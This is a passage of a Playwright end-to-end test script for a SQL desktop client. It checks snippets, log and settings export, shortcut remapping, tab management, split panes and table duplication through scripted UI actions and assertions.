      await page.mouse.move(away.x, away.y + 200);
    }
    // Next and previous statement, from the keyboard.
    await page.keyboard.press("Alt+PageUp");
    await activeLine(1);
    await page.keyboard.press("Alt+PageDown");
    await activeLine(5);
    // F12 on a keyword says there is no table there; on the table's name it opens it.
    await page.keyboard.press("F12");
    await namesPanel.getByText("The name at the cursor is not a table or a column the explorer has read").waitFor();
    for (let i = 0; i < 18; i++) await page.keyboard.press("ArrowRight");
    await page.keyboard.press("F12");
    await details.locator('.object-bar .object-name[title="main.customer"]').waitFor();
    await backToQuery();
    // Reveal in explorer: the table's row in the tree. The cursor is still on `customer`
    // (the focus goes back to the editor without a click, which would move it).
    await namesPanel.locator(".cm-content").focus();
    await page.keyboard.press("Shift+Alt+e");
    await page.locator(".sidebar .revealed", { hasText: "customer" }).waitFor();
    // The explorer as the next steps expect it: the schema and the connection folded again.
    {
      const mainNode = page.getByRole("button", { name: "Expand or collapse schema main" });
      await mainNode.click();
      await page.locator('.connection-row:has-text("Shop (SQLite)") .twisty').click();
      await mainNode.waitFor({ state: "detached" });
    }
    // The outline closes from its button, and the tab from the keyboard.
    await outline.getByRole("button", { name: "Close the outline" }).click();
    await outline.waitFor({ state: "detached" });
    await namesPanel.locator(".cm-content").click();
    await page.keyboard.press("Control+w");
    await page.locator(".tabbar .tab").nth(tabBefore).click();
    await page.waitForFunction((index) => document.querySelectorAll(".tabbar .tab")[index]?.classList.contains("active"), tabBefore);
  }

  // Needs (e2e/steps.mjs): on a Shop query tab, which this step only needs open.
  step("your own snippets: made in Settings, expanded with Tab through its fields, over a built-in one, and a template for new scripts", { needs: ["history: successes, error", "SQLite: aggregation"] });
  {
    const lines = () => page.evaluate(() => [...document.querySelectorAll(".tab-panel:not([hidden]) .cm-content .cm-line")].map((line) => line.textContent).join("\n"));
    const editorShows = (text) => page.waitForFunction((expected) => [...document.querySelectorAll(".tab-panel:not([hidden]) .cm-content .cm-line")].map((line) => line.textContent).join("\n") === expected, text);
    const selected = (text) => page.waitForFunction((expected) => getSelection().toString() === expected, text);
    await withSettings("snippets", async (settings) => {
      await settings.getByText("You have no snippets yet.").waitFor();
      const fill = async (name, description, text) => {
        await settings.locator('input[name="snippetName"]').fill(name);
        await settings.locator('input[name="snippetDescription"]').fill(description);
        await settings.locator('textarea[name="snippetBody"]').fill(text);
        await settings.getByRole("button", { name: "Save snippet" }).click();
      };
      await settings.getByRole("button", { name: "New snippet" }).click();
      // The core decides what a snippet may hold: a name that is not an identifier and a text
      // with a hidden character (a zero-width space) are refused, and nothing is saved.
      await fill("top rows", "", "select 1;");
      await settings.getByRole("alert").filter({ hasText: "a snippet's name is 1 to 32 letters, digits or underscores" }).waitFor();
      await fill("top", "", "select 1;\u200b");
      await settings.getByRole("alert").filter({ hasText: "a snippet's text can only hold text, line breaks and tabs" }).waitFor();
      await fill("top", "The first rows of a table", "SELECT ${1:*} FROM ${2:table} LIMIT ${3:10};${0}");
      await settings.locator('textarea[name="snippetBody"]').waitFor({ state: "detached" });
      await settings.locator(".snippet-list li", { hasText: "The first rows of a table" }).waitFor();
      // A snippet named like a built-in one replaces it.
      await settings.getByRole("button", { name: "New snippet" }).click();
      await fill("upd", "My update", "UPDATE ${1:t} SET ${2:c} = ${3:v};");
      await settings.locator('textarea[name="snippetBody"]').waitFor({ state: "detached" });
      await settings.getByText("replaces the built-in one").waitFor();
      await settings.getByText("replaced by yours").waitFor();
      // The template of new scripts.
      await settings.locator('textarea[name="scriptTemplate"]').fill("-- smoke template\n");
      // Like the other settings it is saved as it changes: when the box is left.
      await settings.locator('textarea[name="scriptTemplate"]').blur();
      await settings.getByRole("button", { name: "Remove template" }).waitFor();
      await shot("05g-snippets-settings-light");
      await darkShot("05g-snippets-settings-dark");
    });
    // The name and Tab expand the snippet; Tab then visits its fields in order.
    await replaceQuery(panel, "top");
    await page.keyboard.press("Tab");
    await editorShows("SELECT * FROM table LIMIT 10;");
    await selected("*");
    await page.keyboard.insertText("id");
    await page.keyboard.press("Tab");
    await selected("table");
    await page.keyboard.insertText("orders");
    await page.keyboard.press("Tab");
    await selected("10");
    await page.keyboard.insertText("5");
    await editorShows("SELECT id FROM orders LIMIT 5;");
    await page.keyboard.press("Shift+Tab");
    await selected("orders");
    // The user's `upd` is what expands now, not the built-in one.
    await replaceQuery(panel, "upd");
    await page.keyboard.press("Tab");
    await editorShows("UPDATE t SET c = v;");
    await selected("t");
    // While typing, the snippet is offered next to the SQL completions, with its description.
    await replaceQuery(panel, "");
    await page.keyboard.type("to");
    await page.locator(".cm-tooltip-autocomplete li", { hasText: "The first rows of a table" }).waitFor();
    await shot("05g-snippet-completion");
    await page.keyboard.press("Escape");
    // A new script starts with the template, the cursor after it.
    const tabsWithSnippets = await page.getByRole("tab").count();
    await page.keyboard.press("Control+t");
    await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length === count + 1, tabsWithSnippets);
    await editorShows("-- smoke template\n");
    await page.keyboard.insertText("select 1;");
    await editorShows("-- smoke template\nselect 1;");
    await page.keyboard.press("Control+w");
    await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length === count, tabsWithSnippets);
    // Deleted again: the built-in snippet is back, and a new script is empty.
    await withSettings("snippets", async (settings) => {
      await settings.getByRole("button", { name: "Delete snippet top" }).click();
      await settings.getByRole("button", { name: "Delete snippet upd" }).click();
      await settings.getByText("You have no snippets yet.").waitFor();
      await settings.getByRole("button", { name: "Remove template" }).click();
      await settings.getByRole("button", { name: "Remove template" }).waitFor({ state: "detached" });
    });
    await replaceQuery(panel, "upd");
    await page.keyboard.press("Tab");
    await editorShows("UPDATE table SET column = value WHERE condition;");
    await replaceQuery(panel, "top");
    await page.keyboard.press("Tab");
    assert.notEqual(await lines(), "SELECT * FROM table LIMIT 10;");
    await page.keyboard.press("Control+t");
    await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length === count + 1, tabsWithSnippets);
    await editorShows("");
    await page.keyboard.press("Control+w");
    await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length === count, tabsWithSnippets);
    await replaceQuery(panel, "select 'unterminated");
  }

  step("Settings › Logs shows the app log by level and exports it (SDB-31)");
  {
    const logFile = join(userDir, "exported.log");
    await withSettings("logs", async (settings) => {
      const entries = settings.getByRole("list", { name: "Log entries" });
      await entries.locator('li[data-level="info"]', { hasText: /SpelaionDB .* started on windows/ }).first().waitFor();
      await shot("05e-logs");
      await settings.getByRole("combobox", { name: "Show" }).selectOption("error");
      await settings.locator('li[data-level="info"]').first().waitFor({ state: "detached" });
      assert.equal(await settings.locator('li[data-level="warning"]').count(), 0, "only errors at that level");
      await settings.getByRole("combobox", { name: "Show" }).selectOption("info");
      await entries.locator('li[data-level="info"]').first().waitFor();
      await page.evaluate((target) => (window.__spelaionSavePath = target), logFile);
      await settings.getByRole("button", { name: "Export log…" }).click();
      await settings.getByRole("status").filter({ hasText: `entries to ${logFile}` }).waitFor();
      await page.evaluate(() => delete window.__spelaionSavePath);
    });
    const exportedLog = readFileSync(logFile, "utf8");
    assert.match(exportedLog, /Z INFO SpelaionDB .* started on windows/);
    assert.doesNotMatch(exportedLog, /password\s*[=:]\s*(?!\*\*\*)\S/i, "no password in the log");
  }

  step("Settings › Keyboard shortcuts lists every command and finds one by its name or by its keys (SDB-447)", { needs: ["history: successes, error"] });
  await withSettings("shortcuts", async (settings) => {
    const rows = settings.locator(".shortcut-table tr[data-command]");
    assert.ok((await rows.count()) > 50, "every command is listed");
    const search = settings.getByRole("searchbox", { name: "Search commands" });
    await search.fill("ctrl + enter");
    const run = settings.locator('tr[data-command="editor.run"]');
    await run.waitFor();
    assert.equal(await run.locator(".shortcut-keys").innerText(), "Ctrl+Enter");
    assert.equal(await settings.locator('tr[data-command="tab.new"]').count(), 0, "other keys are hidden");
    await search.fill("reopen closed");
    assert.equal(await settings.locator('tr[data-command="tab.reopen"] .shortcut-keys').innerText(), "Ctrl+Shift+T");
    await search.fill("no command is called this");
    await settings.getByText("No command matches.").waitFor();
  });
  {
    // Run script gets other keys: they run it and the old ones stop, the palette shows them at
    // once, and Reset gives it its default again. The other steps keep the defaults.
    const resultTab = (name) => panel.locator(".result-tabs button", { hasText: name });
    await withSettings("shortcuts", async (settings) => {
      await settings.getByRole("searchbox", { name: "Search commands" }).fill("run script");
      await settings.getByRole("button", { name: "Change the keys of Run script" }).click();
      const dialog = page.getByRole("dialog", { name: "Keys for Run script" });
      await dialog.waitFor();
      await page.keyboard.press("Control+t");
      await dialog.getByText("Ctrl+T already runs New query.").waitFor();
      await page.keyboard.press("q");
      await dialog.getByText("These keys type or edit text: add Ctrl or Alt").waitFor();
      await page.keyboard.press("Control+Alt+F9");
      await dialog.getByRole("button", { name: "Save" }).click();
      await dialog.waitFor({ state: "detached" });
      const row = settings.locator('tr[data-command="editor.runScript"]');
      assert.equal(await row.locator(".shortcut-keys").innerText(), "Ctrl+Alt+F9");
      await row.getByText("Changed").waitFor();
      await shot("05f-shortcut-changed");
    });
    await replaceQuery(panel, "-- shortcut 447\nselect 447");
    await page.keyboard.press("Control+Alt+F9");
    await resultTab("shortcut 447").waitFor();
    await replaceQuery(panel, "-- old keys\nselect 1");
    await page.keyboard.press("Control+Shift+Enter");
    await twoFrames();
    assert.equal(await panel.locator(".editor-action-cancel").count(), 0, "the old keys start no run");
    assert.equal(await resultTab("old keys").count(), 0, "the old keys no longer run the script");
    await page.keyboard.press("Control+Shift+P");
    const palette = page.getByRole("dialog", { name: "Command palette" });
    await palette.getByRole("combobox").fill("run script");
    assert.equal(await palette.locator('[data-command="editor.runScript"] .menu-shortcut').innerText(), "Ctrl+Alt+F9");
    await page.keyboard.press("Escape");
    await palette.waitFor({ state: "detached" });
    await withSettings("shortcuts", async (settings) => {
      await settings.getByRole("searchbox", { name: "Search commands" }).fill("run script");
      await settings.getByRole("button", { name: "Give Run script its default keys again" }).click();
      await settings.locator('tr[data-command="editor.runScript"] .shortcut-keys', { hasText: "Ctrl+Shift+Enter" }).waitFor();
    });
    await sqlEditor.click();
    await page.keyboard.press("Control+Shift+Enter");
    await resultTab("old keys").waitFor();
    await replaceQuery(panel, "select 'unterminated");
  }

  step("Settings › Export and import: the settings move in one file, checked before anything changes (SDB-31)");
  {
    const settingsFile = join(userDir, "smoke.spelaion-settings");
    await page.evaluate((target) => (window.__spelaionSavePath = target), settingsFile);
    await withSettings("transfer", async (settings) => {
      await settings.getByRole("button", { name: "Export settings…" }).click();
      await settings.getByRole("status").filter({ hasText: `settings to ${settingsFile}` }).waitFor();
    });
    await page.evaluate(() => delete window.__spelaionSavePath);
    const exported = JSON.parse(readFileSync(settingsFile, "utf8"));
    assert.equal(exported.format, "spelaiondb-settings");
    assert.equal(exported.settings.theme, "light");
    assert.equal(exported.settings.recent_folders, undefined, "this computer's folders stay here");
    assert.ok(!JSON.stringify(exported).toLowerCase().includes("password"), "no password in the settings file");
    // Another theme here; the import brings the file's back, after showing what it changes.
    await setTheme("dark", "dark");
    await page.evaluate((target) => (window.__spelaionOpenPath = target), settingsFile);
    await withSettings("transfer", async (settings) => {
      await settings.getByRole("button", { name: "Import settings…" }).click();
      const preview = settings.getByRole("region", { name: "Import these settings?" });
      await preview.waitFor();
      assert.equal(await page.evaluate(() => document.documentElement.dataset.theme), "dark", "nothing changes before the import");
      await shot("05g-settings-import-preview");
      await preview.getByRole("button", { name: "Import settings" }).click();
      await settings.getByRole("heading", { name: "Settings imported" }).waitFor();
      await page.waitForFunction(() => document.documentElement.dataset.theme === "light");
    });
    await page.evaluate(() => delete window.__spelaionOpenPath);
    // A file that is not a settings file is refused, and says nothing changed.
    const notSettings = join(userDir, "not.spelaion-settings");
    writeFileSync(notSettings, "{}");
    await page.evaluate((target) => (window.__spelaionOpenPath = target), notSettings);
    await withSettings("transfer", async (settings) => {
      await settings.getByRole("button", { name: "Import settings…" }).click();
      await settings.getByRole("alert").filter({ hasText: "Could not import settings: this is not a SpelaionDB settings file. Nothing was changed." }).waitFor();
    });
    await page.evaluate(() => delete window.__spelaionOpenPath);
  }

  // Needs (e2e/steps.mjs): closes and reopens a Shop query tab.
  step("tabs: Ctrl+W closes, Ctrl+Shift+T reopens with the SQL, Ctrl+Tab goes back to the previous tab", { needs: ["history: successes, error", "error with its position underlined"] });
  const queryTabCount = await page.locator(".tabbar .tab").count();
  await sqlEditor.click();
  await page.keyboard.press("Control+w");
  await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n, queryTabCount - 1);
  await page.keyboard.press("Control+Shift+T");
  await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n, queryTabCount);
  assert.equal(await panel.locator(".cm-content").innerText(), "select 'unterminated");
  assert.equal(await panel.locator("select").first().evaluate((el) => el.selectedOptions[0].text), "Shop (SQLite) (sqlite)");
  const activeName = () => page.locator(".tabbar .tab.active").innerText();
  const reopened = await activeName();
  await page.keyboard.press("Control+Tab");
  assert.notEqual(await activeName(), reopened);
  // Most recently used first: a second quick Ctrl+Tab comes back.
  await page.keyboard.press("Control+Tab");
  assert.equal(await activeName(), reopened);
  await page.keyboard.press("Control+PageDown");
  assert.notEqual(await activeName(), reopened);
  await page.keyboard.press("Control+PageUp");
  assert.equal(await activeName(), reopened);
  await page.locator(".tabbar .tab.active").focus();
  await page.keyboard.press("ArrowRight");
  assert.notEqual(await activeName(), reopened);
  await page.keyboard.press("ArrowLeft");
  assert.equal(await activeName(), reopened);
  const addTabButton = page.getByRole("button", { name: "New query (Ctrl+T)" });
  assert.ok(await addTabButton.isVisible());
  assert.equal(await addTabButton.evaluate((el) => el.parentElement.classList.contains("tab-strip")), true);
  await addTabButton.click();
  await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n + 1, queryTabCount);
  await page.locator(".tabbar .tab.active .close").click();
  await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n, queryTabCount);
  assert.equal(await activeName(), reopened);
  await shot("05e-tabs-light");
  await setTheme("dark", "dark");
  await shot("05e-tabs-dark");
  await setTheme("light", "light");

  // Needs (e2e/steps.mjs): renames and moves the open tabs.
  step("tab management: rename, pin, duplicate, drag, the Ctrl+Tab switcher, the running indicator and maximized results", { needs: ["error with its position underlined"] });
  {
    const tabs = page.locator(".tabbar .tab");
    const activeTab = page.locator(".tabbar .tab.active");
    const shown = page.locator(".tab-panel:not([hidden])");
    const labels = () => page.locator(".tabbar .tab .tab-label").allInnerTexts();
    const activeLabel = () => activeTab.locator(".tab-label").innerText();
    const tabMenu = page.getByRole("menu", { name: /^Actions for / });
    // Rename from the tab's menu: the name is edited in place, Enter keeps it.
    await activeTab.click({ button: "right" });
    await tabMenu.getByRole("menuitem", { name: /^Rename/ }).click();
    const renameInput = activeTab.locator("input.tab-rename");
    await renameInput.waitFor();
    await renameInput.fill("Orders report");
    await renameInput.press("Enter");
    await renameInput.waitFor({ state: "detached" });
    assert.equal(await activeLabel(), "Orders report");
    // Ctrl+F2 renames too; Escape keeps the old name.
    await page.keyboard.press("Control+F2");
    await renameInput.waitFor();
    await page.keyboard.insertText("Not kept");
    await page.keyboard.press("Escape");
    await renameInput.waitFor({ state: "detached" });
    assert.equal(await activeLabel(), "Orders report");
    // Pin from the menu: pinned tabs sort first, and their × becomes an unpin button.
    await activeTab.click({ button: "right" });
    await tabMenu.getByRole("menuitem", { name: /^Pin/ }).click();
    await page.locator('.tabbar .tab.active[data-pinned="true"]').waitFor();
    assert.equal((await labels())[0], "Orders report");
    assert.equal(await activeTab.locator("button.close").getAttribute("aria-label"), "Unpin Orders report");
    await shot("05f-tab-pinned");
    await page.keyboard.press("Control+Alt+p");
    await page.locator(".tabbar .tab.active:not([data-pinned])").waitFor();
    await page.keyboard.press("Control+Alt+p");
    await page.locator('.tabbar .tab.active[data-pinned="true"]').waitFor();
    // Duplicate (Ctrl+Alt+D): next to it, same SQL and connection, no session, not pinned.
    const beforeCopy = await tabs.count();
    await page.keyboard.press("Control+Alt+d");
    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n + 1, beforeCopy);
    assert.equal(await activeLabel(), "Orders report (copy)");
    assert.equal(await activeTab.getAttribute("data-pinned"), null);
    assert.deepEqual((await labels()).slice(0, 2), ["Orders report", "Orders report (copy)"]);
    assert.equal(await shown.locator(".cm-content").innerText(), "select 'unterminated");
    assert.equal(await shown.locator("select").first().evaluate((el) => el.selectedOptions[0].text), "Shop (SQLite) (sqlite)");
    await page.locator('.tabbar .tab.active[data-status="disconnected"]').waitFor();
    // Drag the copy one place right, then onto the pinned tab: it stays after the pinned ones.
    // As a person would: press once the tab has stopped moving, see it dragged, and let go only
    // when the drop marker shows where it lands (`marker`), aiming again if it does not.
    const dragTab = async (from, to, end, marker) => {
      const a = await settledBox(tabs.nth(from));
      await page.mouse.move(a.x + a.width / 2, a.y + a.height / 2);
      await page.mouse.down();
      await page.mouse.move(a.x + a.width / 2 + (end === "right" ? 12 : -12), a.y + a.height / 2, { steps: 3 });
      await tabs.nth(from).and(page.locator(".dragging")).waitFor();
      for (let attempt = 0; ; attempt++) {
        const b = await settledBox(tabs.nth(to));
        await page.mouse.move((end === "right" ? b.x + b.width - 6 : b.x + 6) + (attempt % 2), b.y + b.height / 2, { steps: attempt === 0 ? 8 : 2 });
        try {
          await marker.waitFor({ timeout: 3_000 });
          return;
        } catch (error) {
          if (attempt < 4) continue;
          throw new Error(`${error.message}\n${JSON.stringify(await page.evaluate(() => [...document.querySelectorAll(".tabbar .tab")].map((tab) => `${tab.textContent} [${tab.className}]`)))}`);
        }
      }
    };
    // A drag selects no text: a press on selected text would drag the text, not the tab.
    const noTextSelected = async () => assert.equal(await page.evaluate(() => window.getSelection().toString()), "");
    const count = await tabs.count();
    // One place right: it lands before the tab after the next one, or after the last tab.
    await dragTab(1, 2, "right", count > 3 ? tabs.nth(3).and(page.locator(".drop-before")) : tabs.nth(2).and(page.locator(".drop-after")));
    await shot("05f-tab-drag");
    await page.mouse.up();
    await page.locator(".tabbar .tab.dragging").waitFor({ state: "detached" });
    assert.equal((await labels())[2], "Orders report (copy)");
    assert.equal(await activeLabel(), "Orders report (copy)");
    await noTextSelected();
    // Right away, the same tab again: onto the pinned tab, it lands just after it.
    await dragTab(2, 0, "left", tabs.nth(1).and(page.locator(".drop-before")));
    await page.mouse.up();
    await page.locator(".tabbar .tab.dragging").waitFor({ state: "detached" });
    assert.deepEqual((await labels()).slice(0, 2), ["Orders report", "Orders report (copy)"]);
    await noTextSelected();
    // Ctrl+Shift+PageDown / PageUp move the active tab by one place.
    await page.keyboard.press("Control+Shift+PageDown");
    assert.equal((await labels())[2], "Orders report (copy)");
    await page.keyboard.press("Control+Shift+PageUp");
    assert.equal((await labels())[1], "Orders report (copy)");
    // Ctrl+Tab: hold Ctrl and press Tab to walk the most recently used tabs; release to switch.
    await page.keyboard.down("Control");
    await page.keyboard.press("Tab");
    const switcher = page.getByRole("listbox", { name: "Recently used tabs" });
    await switcher.waitFor();
    assert.equal(await switcher.getByRole("option", { selected: true }).innerText(), "Orders report");
    await page.keyboard.press("Tab");
    const third = await switcher.getByRole("option", { selected: true }).innerText();
    assert.ok(!third.startsWith("Orders report"), third);
    await shot("05f-tab-switcher");
    await page.keyboard.up("Control");
    await switcher.waitFor({ state: "detached" });
    assert.equal(await activeLabel(), third);
    // Escape keeps the current tab; a click on a row switches to it.
    await page.keyboard.down("Control");
    await page.keyboard.press("Tab");
    await switcher.waitFor();
    await page.keyboard.press("Escape");
    await page.keyboard.up("Control");
    await switcher.waitFor({ state: "detached" });
    assert.equal(await activeLabel(), third);
    await page.keyboard.down("Control");
    await page.keyboard.press("Tab");
    await switcher.getByRole("option", { name: "Orders report (copy)" }).click();
    await page.keyboard.up("Control");
    await switcher.waitFor({ state: "detached" });
    assert.equal(await activeLabel(), "Orders report (copy)");
    // A query running shows on its tab, until it is cancelled.
    await replaceQuery(shown, "with recursive spin(i) as (select 1 union all select i + 1 from spin) select count(*) from spin;");
    await run(shown);
    await activeTab.locator(".tab-running").waitFor();
    assert.equal(await activeTab.locator(".tab-running").getAttribute("aria-label"), "A query is running");
    await shot("05f-tab-running");
    await shown.getByRole("button", { name: "Cancel", exact: true }).click();
    await activeTab.locator(".tab-running").waitFor({ state: "detached" });
    await activeTab.locator(".dot-connected").waitFor();
    // A result cut short says so (SDB-367): cancelling a query while its rows arrive keeps the
    // rows shown, and the strip reads "Partial: cancelled after N rows", not a whole result.
    await replaceQuery(shown, "with recursive spin(i) as (select 1 union all select i + 1 from spin) select i from spin;");
    await run(shown);
    await shown.locator(".grid-host").waitFor();
    await activeTab.locator(".tab-running").waitFor();
    await shown.getByRole("button", { name: "Cancel", exact: true }).click();
    await activeTab.locator(".tab-running").waitFor({ state: "detached" });
    const partialStrip = shown.locator(".statusline .status-partial");
    await partialStrip.waitFor();
    assert.match(await partialStrip.innerText(), /^Partial: cancelled after [\d,]+ rows?$/);
    assert.equal(await shown.locator(".result-tab.active .result-tab-count", { hasText: "(loading)" }).count(), 0, "a cut-short result is not loading any more");
    await shown.getByRole("grid").focus();
    await shown.getByRole("grid").getByRole("gridcell", { name: /^Row 1, i \(.*\): 1$/ }).waitFor();
    await shot("sdb-367-partial-cancelled");
    // Maximize the results (button or Ctrl+Alt+M): the editor hides and comes back unchanged.
    await replaceQuery(shown, "select 1 as maximized;");
    await run(shown);
    await shown.locator(".grid-host").waitFor();
    await shown.getByRole("button", { name: "Maximize results (Ctrl+Alt+M)" }).click();
    await shown.locator(".editor-pane").waitFor({ state: "hidden" });
    await shot("05f-results-maximized");
    await page.keyboard.press("Control+Alt+m");
    await shown.locator(".editor-pane").waitFor({ state: "visible" });
    assert.equal(await shown.locator(".cm-content").innerText(), "select 1 as maximized;");
    await page.keyboard.press("Control+Alt+m");
    await shown.locator(".editor-pane").waitFor({ state: "hidden" });
    await shown.getByRole("button", { name: "Restore the editor (Ctrl+Alt+M)" }).click();
    await shown.locator(".editor-pane").waitFor({ state: "visible" });
    // Each tab item reads its own tab (SDB-110): with the copy running, two new tabs open and the
    // newest is dragged in front of the copy; the copy keeps its spinner, the moved tab its dot.
    const tabNamed = (name) => tabs.filter({ has: page.locator(".tab-label").getByText(name, { exact: true }) });
    const runningCopy = tabNamed("Orders report (copy)");
    await replaceQuery(shown, "with recursive spin(i) as (select 1 union all select i + 1 from spin) select count(*) from spin;");
    await run(shown);
    await runningCopy.locator(".tab-running").waitFor();
    const beforeNew = await tabs.count();
    const newQuery = page.getByRole("button", { name: "New query (Ctrl+T)" });
    await newQuery.click();
    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n + 1, beforeNew);
    const firstNew = await activeLabel();
    await newQuery.click();
    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n + 2, beforeNew);
    const moved = await activeLabel();
    const order = await labels();
    const copyAt = order.indexOf("Orders report (copy)");
    await dragTab(order.indexOf(moved), copyAt, "left", tabs.nth(copyAt).and(page.locator(".drop-before")));
    await page.mouse.up();
    await page.locator(".tabbar .tab.dragging").waitFor({ state: "detached" });
    const reordered = await labels();
    assert.equal(reordered.indexOf(moved), copyAt, reordered.join(" | "));
    assert.equal(reordered.indexOf("Orders report (copy)"), copyAt + 1, reordered.join(" | "));
    assert.equal(await activeLabel(), moved);
    await runningCopy.locator(".tab-running").waitFor();
    await tabNamed(moved).locator(".tab-running").waitFor({ state: "detached" });
    await shot("sdb-110-tab-reorder-running");
    // The two new tabs closed, the copy's run cancelled: as the steps below expect.
    for (const name of [moved, firstNew]) {
      await tabNamed(name).hover();
      await tabNamed(name).locator("button.close").click();
      await tabNamed(name).waitFor({ state: "detached" });
    }
    assert.equal(await tabs.count(), beforeNew);
    await runningCopy.click();
    await shown.getByRole("button", { name: "Cancel", exact: true }).click();
    await runningCopy.locator(".tab-running").waitFor({ state: "detached" });
    await runningCopy.locator(".dot-connected").waitFor();
    // Back as it was for the next steps: the copy closed, the original unpinned.
    await page.keyboard.press("Control+w");
    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n, beforeCopy);
    await tabs.first().click();
    assert.equal(await activeLabel(), "Orders report");
    await activeTab.getByRole("button", { name: "Unpin Orders report" }).click();
    await page.locator(".tabbar .tab.active:not([data-pinned])").waitFor();
  }

  // Needs (e2e/steps.mjs): puts two open tabs side by side.
  step("split view: two tabs side by side and one above the other, each with its own connection row, resized and focused (SDB-30)", { needs: ["SQLite: aggregation", "error with its position underlined"] });
  {
    const tabs = page.locator(".tabbar .tab");
    const activeTab = page.locator(".tabbar .tab.active");
    const workspace = page.locator(".editor-workspace");
    const panes = page.locator(".tab-panel:not([hidden])");
    const tabMenu = page.getByRole("menu", { name: /^Actions for / });
    const before = await tabs.count();
    const first = await activeTab.locator(".tab-label").innerText();
    // Split right on the active tab: the tab used before it opens beside it, and takes the focus.
    await activeTab.click({ button: "right" });
    await tabMenu.getByRole("menuitem", { name: "Split right" }).click();
    await page.locator(".editor-workspace.split-right").waitFor();
    assert.equal(await panes.count(), 2);
    assert.equal(await tabs.count(), before, "no tab is opened when another one can go beside");
    assert.equal(await page.locator('.tab-panel[data-pane="second"]').evaluate((el) => el.classList.contains("focused-pane")), true);
    const second = await activeTab.locator(".tab-label").innerText();
    assert.notEqual(second, first);
    assert.equal(await page.locator(".tabbar .tab.beside .tab-label").innerText(), first);
    // Each pane is its own tab: its own toolbar, with its own connection.
    for (const pane of ["first", "second"]) {
      assert.ok(await page.locator(`.tab-panel[data-pane="${pane}"] .toolbar`).first().isVisible(), `${pane} pane's toolbar`);
    }
    // Side by side: the panes share the width, the separator between them.
    const [left, right] = await Promise.all(["first", "second"].map((pane) => page.locator(`.tab-panel[data-pane="${pane}"]`).boundingBox()));
    assert.ok(left.x + left.width <= right.x && Math.abs(left.y - right.y) < 2, JSON.stringify({ left, right }));
    // The separator: arrows (Shift: bigger steps), Home to its limit, a double click back to equal.
    const separator = page.getByRole("separator", { name: "Resize the split panes" });
    assert.equal(await separator.getAttribute("aria-valuenow"), "50");
    await separator.focus();
    await page.keyboard.press("Shift+ArrowRight");
    assert.equal(await separator.getAttribute("aria-valuenow"), "60");
    await page.keyboard.press("Home");
    assert.equal(await separator.getAttribute("aria-valuenow"), "20");
    await separator.dblclick();
    assert.equal(await separator.getAttribute("aria-valuenow"), "50");
    // A click inside the other pane makes its tab the active one; the strip follows.
    // (A pointer down on the pane itself: a click at some point could land on its pickers.)
    await page.locator('.tab-panel[data-pane="first"]').dispatchEvent("pointerdown", { button: 0, bubbles: true });
    await page.locator('.tab-panel[data-pane="first"].focused-pane').waitFor();
    assert.equal(await activeTab.locator(".tab-label").innerText(), first);
    assert.equal(await page.locator(".tabbar .tab.beside .tab-label").innerText(), second);
    await shot("sdb-30-split-right-light");
    await setTheme("dark", "dark");
    await shot("sdb-30-split-right-dark");
    await setTheme("light", "light");
    // The palette moves the focus to the other pane.
    await page.keyboard.press("Control+Shift+P");
    const commandPalette = page.getByRole("dialog", { name: "Command palette" });
    await commandPalette.getByRole("combobox").fill("focus the other split pane");
    await page.keyboard.press("Enter");
    await commandPalette.waitFor({ state: "detached" });
    await page.locator('.tab-panel[data-pane="second"].focused-pane').waitFor();
    // Split down: the same two tabs, one above the other.
    await activeTab.click({ button: "right" });
    await tabMenu.getByRole("menuitem", { name: "Split down" }).click();
    await page.locator(".editor-workspace.split-down").waitFor();
    const [top, bottom] = await Promise.all(["first", "second"].map((pane) => page.locator(`.tab-panel[data-pane="${pane}"]`).boundingBox()));
    assert.ok(top.y + top.height <= bottom.y && Math.abs(top.x - bottom.x) < 2, JSON.stringify({ top, bottom }));
    await shot("sdb-30-split-down-light");
    // Another tab chosen in the strip takes the focused pane's place; the other pane stays.
    const third = tabs.filter({ hasNotText: first }).filter({ hasNotText: second }).first();
    if (await third.count()) {
      const thirdName = await third.locator(".tab-label").innerText();
      await third.click();
      assert.equal(await page.locator(".tabbar .tab.beside .tab-label").innerText(), first);
      assert.equal(await activeTab.locator(".tab-label").innerText(), thirdName);
      await page.locator(".tabbar .tab", { hasText: second }).first().click();
    }
    // Close split: one pane again, the focused tab kept, no tab closed.
    await activeTab.click({ button: "right" });
    await tabMenu.getByRole("menuitem", { name: "Close split" }).click();
    await workspace.and(page.locator(":not(.split-down)")).waitFor();
    assert.equal(await panes.count(), 1);
    assert.equal(await tabs.count(), before);
    assert.equal(await page.locator(".tabbar .tab.beside").count(), 0);
    // Back to the tab the step started on, for the steps below.
    await page.locator(".tabbar .tab", { hasText: first }).first().click();
    assert.equal(await activeTab.locator(".tab-label").innerText(), first);
  }

  step("explorer: view rows and generate SQL written by the core");
  await page.locator('.connection-row:has-text("Shop (SQLite)") .twisty').click();
  const mainSchemaNode = page.getByRole("button", { name: "Expand or collapse schema main" });
  assert.equal(await mainSchemaNode.evaluate((el) => getComputedStyle(el).cursor), "pointer");
  await mainSchemaNode.click();

  // Needs (e2e/steps.mjs): in Shop's schema main, which the explorer step expanded.
  step("duplicate a table: its statements and what the copy keeps shown first, run in a tab of its own (SDB-394)", { needs: ["explorer: view rows and generate SQL written by the core"] });
  {
    // The Tables folder, opened here and closed again for the steps after it.
    const tables = page.getByRole("button", { name: "Expand or collapse Tables", exact: true });
    await tables.click();
    const customer = page.getByRole("button", { name: "Expand or collapse customer", exact: true });
    await customer.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Duplicate table…" }).click();
    const duplicate = page.getByRole("dialog", { name: "Duplicate customer" });
    await duplicate.getByLabel("SQL that will run").filter({ hasText: "CREATE TABLE customer_copy (" }).waitFor();
    await duplicate.getByText("The copy keeps:", { exact: false }).waitFor();
    await duplicate.getByLabel("Copy its rows too").check();
